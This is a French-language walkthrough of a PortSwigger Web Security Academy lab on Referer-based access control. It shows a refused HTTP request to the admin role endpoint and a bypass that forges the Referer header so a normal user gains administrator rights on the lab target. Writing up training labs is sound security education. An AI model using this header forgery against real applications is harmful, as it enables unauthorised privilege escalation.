---
icon: user-lock
---

# Contrôle d’accès basé sur l’en-tête Referer

### Referer-based access control

{% embed url="https://portswigger.net/web-security/access-control/lab-referer-based-access-control" %}

Ce laboratoire applique un contrôle d’accès aux fonctionnalités d’administration en se basant sur l’en-tête **Referer**.\
On peut d’abord explorer le panneau d’administration en se connectant avec les identifiants **administrator:admin**.

Pour résoudre le lab, il faut se connecter avec l’utilisateur **wiener:peter** et exploiter la mauvaise validation du Referer pour obtenir un rôle administrateur.

#### **1. Contexte**

* Cookie de session de _wiener_

```bash
cIA2AyZn2GhizvLK7VR8SUCMcdezZcFl
```

* Lorsqu’on tente de modifier les rôles sans en-tête supplémentaire, l’application refuse l’accès :

```http
GET /admin-roles?username=wiener&action=upgrade HTTP/2
Host: 0a19008c034b40de834b14e0009a0062.web-security-academy.net
Cookie: session=cIA2AyZn2GhizvLK7VR8SUCMcdezZcFl
```

<figure><img src="../../.gitbook/assets/{4FB731A4-75CC-41AA-9204-B4FCA7BD97AB}.png" alt=""><figcaption></figcaption></figure>

La réponse indique que l’utilisateur n’a pas les droits nécessaires.

#### **2. Contournement du contrôle Referer**

Si l’on ajoute un en-tête **Referer** pointant vers une page admin légitime, l’application accepte l’opération

```bash
Referer: https://0a19008c034b40de834b14e0009a0062.web-security-academy.net/admin
```

Avec cet en-tête ajouté, la promotion de _wiener_ devient possible et l’accès administrateur est obtenu.

<figure><img src="../../.gitbook/assets/{D7334A97-937F-4269-BDA5-FFCF078F35E0}.png" alt=""><figcaption></figcaption></figure>
